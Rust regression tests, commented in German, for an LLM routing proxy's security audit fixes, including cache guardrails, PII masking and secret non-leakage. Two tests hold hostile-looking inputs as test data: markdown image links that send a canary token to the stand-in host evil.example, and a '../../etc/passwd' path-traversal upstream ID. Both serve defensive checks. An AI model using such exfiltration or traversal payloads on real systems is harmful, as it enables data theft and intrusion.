#![allow(clippy::await_holding_lock)] // Serial-Lock über awaits ist hier gewollt (eine DB je Prozess)
//! Audit-8-Regressionstests (Workstream proxy): H6/H7/H9/M10/M11/M13/M14/M18, started, ws.expect, fixed_key.
mod common;

use axum::Router;
use axum::body::Bytes;
use axum::response::IntoResponse;
use axum::routing::{get, post};
use common::{FakeUpstream, TestApp, init_env};
use llmrouter::core::Route;
use llmrouter::core::limits;
use llmrouter::db::{self, Row, RowExt};
use llmrouter::ext::gw_guard::store;
use llmrouter::ext::v3::{canary, pii_vault};
use llmrouter::proxy::stream::{Bill, Guard, prompt_obj};
use llmrouter::security;
use llmrouter::translate::stream::Meter;
use parking_lot::Mutex;
use serde_json::{Value, json};
use std::sync::Arc;

fn serial() -> parking_lot::MutexGuard<'static, ()> {
    static S: std::sync::OnceLock<parking_lot::Mutex<()>> = std::sync::OnceLock::new();
    init_env();
    S.get_or_init(|| parking_lot::Mutex::new(())).lock()
}

fn mkuser(email: &str) -> (i64, i64, String) {
    let uid = db::ex(
        "INSERT INTO users(email, pw_hash, role, active, exempt, created_at) VALUES(?,'x','user',1,1,?)",
        &[&email, &db::now()],
    );
    let raw = security::new_api_key();
    let kid = db::ex(
        "INSERT INTO api_keys(user_id, name, prefix, key_hash, active, created_at) VALUES(?,'t','test',?,1,?)",
        &[&uid, &security::hash_key(&raw), &db::now()],
    );
    (uid, kid, raw)
}

fn user_row(uid: i64) -> Row {
    db::q1("SELECT * FROM users WHERE id=?", &[&uid]).expect("user")
}
fn key_row(kid: i64) -> Row {
    db::q1("SELECT * FROM api_keys WHERE id=?", &[&kid]).expect("key")
}

// --- H6: SseParser-Limit + finish() ---
#[test]
fn h6_sse_parser_limit_and_finish() {
    let _g = serial();
    use llmrouter::translate::stream::{SseParser, parse_all, MAX_EVENT_BYTES};
    // finish() ohne trailing newline liefert das letzte (usage-)Event, kein Doppel-Event danach.
    let ev = parse_all(&[b"event: message_delta\ndata: {\"usage\":{\"output_tokens\":3}}"]);
    assert_eq!(ev.len(), 1);
    assert_eq!(ev[0].0.as_deref(), Some("message_delta"));
    let ev = parse_all(&[b"data: {\"a\":1}\n\n"]);
    assert_eq!(ev.len(), 1);
    // Über 8 MB in einem Event (kein \n) → Fehler, bleibt im Fehlerzustand.
    let mut p = SseParser::new();
    let mut big = b"data: ".to_vec();
    big.extend(std::iter::repeat_n(b'a', MAX_EVENT_BYTES + 1));
    assert!(p.push(&big).is_err());
    assert!(p.push(b"data: x\n\n").is_err());
    assert_eq!(p.finish(), None);
    // Viele data-Zeilen zusammen über dem Limit → Fehler.
    let mut p = SseParser::new();
    let chunk = format!("data: {}\n", "a".repeat(1024 * 1024));
    let mut err = false;
    for _ in 0..10 {
        if p.push(chunk.as_bytes()).is_err() {
            err = true;
            break;
        }
    }
    assert!(err);
}

// --- M10: Schätzung + prompt_obj ---
#[test]
fn m10_tools_and_system_counted_without_double_count() {
    let _g = serial();
    let route = Route { price_in: 1.0, price_out: 1.0, max_output: Some(100), ..Default::default() };
    let base = json!({"model": "x", "messages": [{"role": "user", "content": "hi"}], "max_tokens": 100});
    let (_, t0) = limits::est_request(&base, Some(&route));
    // tools immer mitzählen
    let mut with_tools = base.clone();
    with_tools["tools"] = json!([{"type": "function", "function": {"name": "f", "description": "x".repeat(300), "parameters": {"type": "object"}}}]);
    let (_, t1) = limits::est_request(&with_tools, Some(&route));
    assert!(t1 > t0 + 50, "tools müssen zählen: {t0} -> {t1}");
    // separates Top-Level-system neben messages (String und Block-Array)
    let mut with_sys = base.clone();
    with_sys["system"] = json!("y".repeat(600));
    let (_, t2) = limits::est_request(&with_sys, Some(&route));
    assert!(t2 > t0 + 100, "system muss zählen: {t0} -> {t2}");
    let mut with_sys_arr = base.clone();
    with_sys_arr["system"] = json!([{"type": "text", "text": "z".repeat(600)}]);
    let (_, t3) = limits::est_request(&with_sys_arr, Some(&route));
    assert!(t3 > t0 + 100, "system-Array muss zählen: {t0} -> {t3}");
    // Doppelzählung vermeiden: system schon als System-Nachricht in messages (an_to_oa-Fall)
    let dup = json!({"model": "x", "max_tokens": 100, "system": "sysdup",
        "messages": [{"role": "system", "content": "sysdup"}, {"role": "user", "content": "hi"}]});
    let nodup = json!({"model": "x", "max_tokens": 100,
        "messages": [{"role": "system", "content": "sysdup"}, {"role": "user", "content": "hi"}]});
    assert_eq!(
        limits::est_request(&dup, Some(&route)).1,
        limits::est_request(&nodup, Some(&route)).1,
        "verschobenes system darf nicht doppelt zählen"
    );
    // prompt_obj (Abbruch-Schätzung): tools + separates system dabei, ohne Dublette
    let po = prompt_obj(&with_sys).expect("prompt");
    let joined = po.to_string();
    assert!(joined.contains(&"y".repeat(100)), "prompt_obj muss system enthalten");
    let po2 = prompt_obj(&with_tools).expect("prompt");
    assert!(po2.to_string().contains("function"), "prompt_obj muss tools enthalten");
    let po3 = prompt_obj(&dup).expect("prompt");
    assert_eq!(po3.as_array().unwrap().len(), 2, "kein doppeltes system in prompt_obj: {po3}");
    // Bilder bleiben pauschal (kein Text-Token-Zählen der Base64-Länge)
    let img = json!({"model": "x", "max_tokens": 100, "messages": [{"role": "user", "content": [
        {"type": "image_url", "image_url": {"url": format!("data:image/png;base64,{}", "A".repeat(400_000))}}]}]});
    let (_, ti) = limits::est_request(&img, Some(&route));
    assert!(ti < 10_000, "Base64-Bild darf nicht als Text zählen: {ti}");
}

// --- M11: Ticket-Struct, parallele identische Requests ---
#[test]
fn m11_ticket_carries_team_and_dept() {
    let _g = serial();
    let (uid, kid, _raw) = mkuser("m11@example.org");
    let tid = db::ex("INSERT INTO teams(name, slug, created_at) VALUES('M11Team','m11-team',?)", &[&db::now()]);
    db::ex("UPDATE api_keys SET team_id=? WHERE id=?", &[&tid, &kid]);
    let user = user_row(uid);
    let key_team = key_row(kid);
    let mut key_plain = key_row(kid);
    key_plain.insert("team_id".into(), json!(0));
    let body = json!({"model": "x", "messages": [{"role": "user", "content": "hi"}], "max_tokens": 100});
    let route = Route { price_in: 1.0, price_out: 1.0, max_output: Some(100), ..Default::default() };
    let (ok1, _, t1) = limits::reserve_candidates(&user, &body, Some(std::slice::from_ref(&route)), Some(&key_team));
    let (ok2, _, t2) = limits::reserve_candidates(&user, &body, Some(std::slice::from_ref(&route)), Some(&key_plain));
    assert!(ok1 && ok2);
    let (t1, t2) = (t1.expect("t1"), t2.expect("t2"));
    assert_eq!(t1.team_id, Some(tid));
    assert_eq!(t2.team_id, None);
    assert_eq!(t1.cost, t2.cost);
    let (tc1, _) = limits::team_inflight(tid);
    assert!(tc1 > 0.0, "Team-Reservierung muss stehen");
    // Freigabe des teamlosen Tickets darf die Team-Reservierung NICHT löschen (alter FIFO-Bug).
    limits::release(Some(t2));
    let (tc2, _) = limits::team_inflight(tid);
    assert_eq!(tc2, tc1, "teamloses Release darf Team nicht anfassen");
    limits::release(Some(t1));
    let (tc3, _) = limits::team_inflight(tid);
    assert!(tc3 < 1e-9, "Team-Reservierung muss nach eigenem Release weg sein: {tc3}");
    assert_eq!(limits::inflight_of(uid), 0);
}

// --- M13: PII-Begriffe validieren + fail-closed ---
#[test]
fn m13_pii_terms_validation_and_fail_closed() {
    let _g = serial();
    assert!(pii_vault::validate_terms("Anna Schmidt, Max").is_ok());
    assert!(pii_vault::validate_terms(&"x".repeat(200)).is_err(), "zu langer Begriff");
    let many = (0..(pii_vault::MAX_TERMS + 1)).map(|i| format!("Begriff{i}")).collect::<Vec<_>>().join(",");
    assert!(pii_vault::validate_terms(&many).is_err(), "zu viele Begriffe");
    let total = "a".repeat(pii_vault::MAX_TERMS_TOTAL_CHARS + 1);
    // Einzelbegriff über 128 wird schon als zu lang abgelehnt; Gesamtlänge über viele kurze:
    let many_long = (0..150).map(|i| format!("BegriffNumber{i:03}xxxx")).collect::<Vec<_>>().join(",");
    assert!(pii_vault::validate_terms(&many_long).is_ok()); // 150 kurze Begriffe sind legitim
    let _ = total;
    // Kaputte Begriffe (DB direkt, ohne Validierung gesetzt): tokenize_request_body muss fehlschlagen.
    db::set_setting("pii_vault_terms", &"a".repeat(20_000));
    db::set_setting("pii_vault_on", "1");
    assert!(pii_vault::terms_broken(), "überlange Begriffe müssen als kaputt gelten (Regex-Limit)");
    let mut b = json!({"messages": [{"role": "user", "content": "Hallo Anna"}]});
    assert!(pii_vault::tokenize_request_body(4242, "m13", &mut b, db::now()).is_err());
    db::set_setting("pii_vault_terms", "");
    assert!(!pii_vault::terms_broken());
    assert!(pii_vault::tokenize_request_body(4242, "m13", &mut json!({"messages": []}), db::now()).is_ok());
}

// --- M18 is in canary unit tests; hier HTTP-Deckung über output_guard ---
#[test]
fn m18_canary_exfil_and_docs() {
    let _g = serial();
    let tok = canary::new_token();
    assert!(canary::inspect_text(&format!("![x](https://evil.example/leak/{tok})"), Some(&tok)).is_some());
    assert!(canary::inspect_text("[Doku](https://docs.example.com/v1/chat/completions)", Some(&tok)).is_none());
    assert!(canary::inspect_text("![Logo](https://example.com/assets/logo.png)", Some(&tok)).is_none());
    assert!(canary::inspect_text("<img src=\"https://evil.example/?d=1234567890abcdef\">", Some(&tok)).is_some());
    let mut body = json!({"messages": [{"role": "system", "content": [{"type": "text", "text": "Hallo"}]}]});
    canary::inject_openai(&mut body, &tok);
    assert!(body["messages"][0]["content"][0]["text"].as_str().unwrap().contains(&tok), "{body}");
}

// --- started: nie gepollter Stream ohne Upstream-Event → keine 499-Buchung, Ticket frei ---
#[test]
fn started_never_polled_releases_without_booking() {
    let _g = serial();
    let (uid, _kid, _raw) = mkuser("started@example.org");
    let user = user_row(uid);
    let body = json!({"model": "x", "messages": [{"role": "user", "content": "hi"}], "max_tokens": 10});
    let route = Route { price_in: 1.0, price_out: 1.0, max_output: Some(10), ..Default::default() };
    let (ok, _, ticket) = limits::reserve(&user, &body, Some(&route), None);
    assert!(ok);
    assert_eq!(limits::inflight_of(uid), 1);
    let gen_id = format!("gen_started_{}", uuid::Uuid::new_v4().simple());
    let mut log = Row::new();
    log.insert("user_id".into(), json!(uid));
    log.insert("gen_id".into(), json!(gen_id.clone()));
    let bill = Bill {
        route: route.clone(),
        log,
        t0: db::now(),
        messages: prompt_obj(&body),
        up_id: None,
        tier: None,
        gen_id: gen_id.clone(),
        ticket,
        upstream_seen: false,
        fee_body: None,
    };
    let before = db::q1("SELECT COUNT(*) n FROM usage WHERE gen_id=?", &[&gen_id]).map(|r| r.i64("n")).unwrap_or(0);
    {
        let _g = Guard::new_for_test(bill, Arc::new(Mutex::new(Meter::new(db::now()))));
        // Nie gepollt (kein started), kein Upstream-Event → Drop gibt nur frei.
    }
    assert_eq!(limits::inflight_of(uid), 0, "Reservierung muss frei sein");
    let after = db::q1("SELECT COUNT(*) n FROM usage WHERE gen_id=?", &[&gen_id]).map(|r| r.i64("n")).unwrap_or(0);
    assert_eq!(before, after, "keine 499-Zeile für nie gepollten Stream");
}

// --- fixed_key: nie rohes JSON ---
#[tokio::test]
async fn fixed_key_never_returns_raw_json() {
    let _g = serial();
    let pid = db::ex(
        "INSERT INTO providers(name,label,type,base_url,api_key_enc,enabled,created_at) VALUES('fkprov','FK','openai','http://127.0.0.1:9/v1',?,1,?)",
        &[&security::encrypt("{\"client_secret\":\"geheim123\",\"token_url\":\"https://example.org/token\"}"), &db::now()],
    );
    let enc = db::q1("SELECT api_key_enc FROM providers WHERE id=?", &[&pid]).unwrap().opt_str("api_key_enc").map(str::to_string);
    let r = llmrouter::proxy::credentials::fixed_key(pid, enc.as_deref()).await;
    match r {
        Ok(k) => assert!(!k.contains("geheim123") && !k.starts_with('{'), "nie JSON-Leak: {k}"),
        Err(e) => assert!(e.contains("fkprov") && !e.contains("geheim123"), "Fehler ohne Secret: {e}"),
    }
    db::ex("DELETE FROM providers WHERE id=?", &[&pid]);
}

// --- H9 + M14 via HTTP/TestApp ---
fn says_upstream() -> Router {
    Router::new().fallback(post(|raw: Bytes| async move {
        let body: Value = serde_json::from_slice(&raw).unwrap_or_default();
        let ask = body["messages"].as_array().and_then(|m| m.last()).and_then(|m| m["content"].as_str()).unwrap_or("").to_string();
        let text = if ask.contains("sag:") {
            ask.split("sag:").nth(1).unwrap_or("").trim().trim_matches('"').to_string()
        } else {
            "Antwort mit a@example.org und Projekt Phönix".to_string()
        };
        let usage = json!({"prompt_tokens": 5, "completion_tokens": 5, "total_tokens": 10});
        axum::Json(json!({"id": "x1", "object": "chat.completion", "model": "up",
            "choices": [{"index": 0, "finish_reason": "stop", "message": {"role": "assistant", "content": text}}], "usage": usage})).into_response()
    }))
}

#[tokio::test]
async fn h9_cache_hit_rechecked_and_masked() {
    let _g = serial();
    let app = TestApp::spawn().await;
    let up = FakeUpstream::spawn(says_upstream()).await;
    let pid = db::ex(
        "INSERT INTO providers(name,label,type,base_url,api_key_enc,enabled,created_at,stream_usage) VALUES('a8cache','A8','openai',?,?,1,?,1)",
        &[&up.base, &security::encrypt("sk-up"), &db::now()],
    );
    let mid = db::ex("INSERT INTO models(slug,name,author,enabled,created_at) VALUES('a8cache/m','m','a8',1,?)", &[&db::now()]);
    db::ex("INSERT INTO routes(model_id,provider_id,upstream_model,price_in,price_out,enabled) VALUES(?,?,'up',1.0,1.0,1)", &[&mid, &pid]);
    let (_uid, kid, key) = mkuser("h9cache@example.org");
    db::ex("DELETE FROM response_cache WHERE user_id=?", &[&_uid]);
    db::ex("DELETE FROM guardrails WHERE scope='global'", &[]);
    store::invalidate();
    // Begriffe von Anfang an setzen (sie stecken im Cache-Hash) – nur die Output-Prüfung kommt später dazu.
    store::save("global", &json!({"blocked_terms": ["Projekt Phönix"]}), true, None);
    db::set_setting("output_guardrails_on", "0");
    db::set_setting("pii_vault_on", "0");
    let body = json!({"model": "a8cache/m", "max_tokens": 50, "messages": [{"role": "user", "content": "sag:Antwort mit a@example.org"}]});
    async fn send(app: &TestApp, key: &str, b: Value) -> (u16, String, Option<String>) {
        let r = reqwest::Client::new().post(app.url("/v1/chat/completions")).bearer_auth(key).header("x-llmrouter-cache", "true").json(&b).send().await.unwrap();
        let st = r.status().as_u16();
        let hit = r.headers().get("x-llmrouter-cache").and_then(|v| v.to_str().ok()).map(str::to_string);
        (st, r.text().await.unwrap(), hit)
    }
    let (st, _t, hit) = send(&app, &key, body.clone()).await;
    assert_eq!(st, 200);
    assert_eq!(hit.as_deref(), Some("MISS"));
    // Jetzt nur die Output-Prüfung AN (Begriffe/Hash unverändert): Treffer muss maskieren statt Klartext liefern.
    db::set_setting("output_guardrails_on", "1");
    let (st, t, hit) = send(&app, &key, body.clone()).await;
    assert_eq!(hit.as_deref(), Some("HIT"), "Treffer erwartet: {st} {t}");
    assert!(st == 200 && !t.contains("a@example.org"), "PII muss auch im Cache maskiert sein: {t}");
    // Begriff in Antwort UND Regel aktiv → Sperre wie live.
    db::ex("UPDATE response_cache SET response=replace(response, 'a@example.org', 'Projekt Phönix') WHERE user_id=?", &[&_uid]);
    let (st, t, _hit) = send(&app, &key, body.clone()).await;
    assert!(st >= 400 && !t.contains("Phönix"), "Cache-Treffer mit gesperrtem Begriff muss sperren: {st} {t}");
    // Aufräumen
    db::ex("DELETE FROM response_cache WHERE user_id=?", &[&_uid]);
    db::ex("DELETE FROM guardrails WHERE scope='global'", &[]);
    store::invalidate();
    db::set_setting("output_guardrails_on", "0");
    db::ex("DELETE FROM routes WHERE model_id=?", &[&mid]);
    db::ex("DELETE FROM models WHERE id=?", &[&mid]);
    db::ex("DELETE FROM providers WHERE id=?", &[&pid]);
    let _ = kid;
}

/// Der Embedding-Aufruf des semantischen Caches zählt beim Sub-Key als eigener Request und entfällt ohne Kontingent.
#[tokio::test]
async fn semantic_cache_counts_against_sub_key() {
    let _g = serial();
    let app = TestApp::spawn().await;
    let up = FakeUpstream::spawn(Router::new().fallback(post(|| async {
        axum::Json(json!({"object": "list", "model": "up", "data": [{"index": 0, "object": "embedding", "embedding": [0.6, 0.8]}], "usage": {"prompt_tokens": 1, "total_tokens": 1}}))
    })))
    .await;
    let pid = db::ex(
        "INSERT INTO providers(name,label,type,base_url,api_key_enc,enabled,created_at) VALUES('a9emb','A9','openai',?,?,1,?)",
        &[&up.base, &security::encrypt("sk-up"), &db::now()],
    );
    let mid = db::ex("INSERT INTO models(slug,name,author,enabled,created_at) VALUES('a9emb/e','e','a9',1,?)", &[&db::now()]);
    db::ex("INSERT INTO routes(model_id,provider_id,upstream_model,price_in,price_out,enabled) VALUES(?,?,'up',1.0,0.0,1)", &[&mid, &pid]);
    db::set_setting("rcache_embed_model", "a9emb/e");
    let (uid, _, key) = mkuser("a9emb@example.org");
    let sub: Value = app.client.post(app.url("/v1/keys/ephemeral")).bearer_auth(&key).json(&json!({"max_requests": 1})).send().await.unwrap().json().await.unwrap();
    let raw = sub["key"].as_str().unwrap_or_else(|| panic!("{sub}"));
    let (sub_key, _) = llmrouter::core::key::lookup_key(raw).expect("Sub-Key");
    let rq = llmrouter::proxy::util::Rq { headers: Default::default(), path: "/v1/chat/completions".into(), query: Default::default() };
    let user = user_row(uid);
    let embed = async || llmrouter::proxy::handle::embed(&app.state, &rq, &sub_key, &user, "hallo").await;
    assert_eq!(embed().await, Some(vec![0.6, 0.8]));
    let used = || db::q1("SELECT used_requests n FROM ephemeral_keys WHERE id=?", &[&sub["id"].as_i64()]).unwrap().i64("n");
    assert_eq!(used(), 1);
    assert_eq!(embed().await, None, "Kontingent verbraucht");
    assert_eq!(used(), 1);
    assert_eq!(limits::inflight_of(uid), 0, "Reservierung ist frei");
    db::set_setting("rcache_embed_model", "");
    for (t, id) in [("routes WHERE model_id", mid), ("models WHERE id", mid), ("providers WHERE id", pid)] {
        db::ex(&format!("DELETE FROM {t}=?"), &[&id]);
    }
}

#[tokio::test]
async fn m14_invalid_upstream_id_ends_job() {
    let _g = serial();
    let app = TestApp::spawn().await;
    let up = FakeUpstream::spawn(Router::new().route("/or/api/v1/videos/job-1", get(|| async { (axum::http::StatusCode::OK, axum::Json(json!({"id": "job-1", "status": "completed"}))) }))).await;
    let pid = db::ex(
        "INSERT INTO providers(name,label,type,base_url,api_key_enc,enabled,created_at) VALUES('a8vid','A8V','openai',?, ?,1,?)",
        &[&format!("{}/or/api/v1", up.base), &security::encrypt("sk-up"), &db::now()],
    );
    let mid = db::ex("INSERT INTO models(slug,name,author,enabled,created_at) VALUES('a8vid/m','m','a8v',1,?)", &[&db::now()]);
    let rid = db::ex("INSERT INTO routes(model_id,provider_id,upstream_model,price_in,price_out,enabled) VALUES(?,?,'up',1.0,1.0,1)", &[&mid, &pid]);
    let (uid, kid, key) = mkuser("m14@example.org");
    let vid = format!("vid_m14_{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
    db::ex(
        "INSERT INTO videos(id,user_id,key_id,model,route_id,upstream_id,status,request,est_cost,created_at,checked_at) VALUES(?,?,?,?,?,'../../etc/passwd','pending','{}',0.5,?,0)",
        &[&vid, &uid, &kid, &"a8vid/m", &rid, &db::now()],
    );
    let r = app.client.get(app.url(&format!("/v1/videos/{vid}"))).bearer_auth(&key).send().await.unwrap();
    assert_eq!(r.status(), 200);
    let v = db::q1("SELECT * FROM videos WHERE id=?", &[&vid]).expect("video");
    assert_eq!(v.str("status"), "failed", "ungültige ID muss Job beenden");
    assert!(v.bool("booked"), "Reservierung muss freigegeben/gebucht sein");
    db::ex("DELETE FROM videos WHERE id=?", &[&vid]);
    db::ex("DELETE FROM routes WHERE model_id=?", &[&mid]);
    db::ex("DELETE FROM models WHERE id=?", &[&mid]);
    db::ex("DELETE FROM providers WHERE id=?", &[&pid]);
}
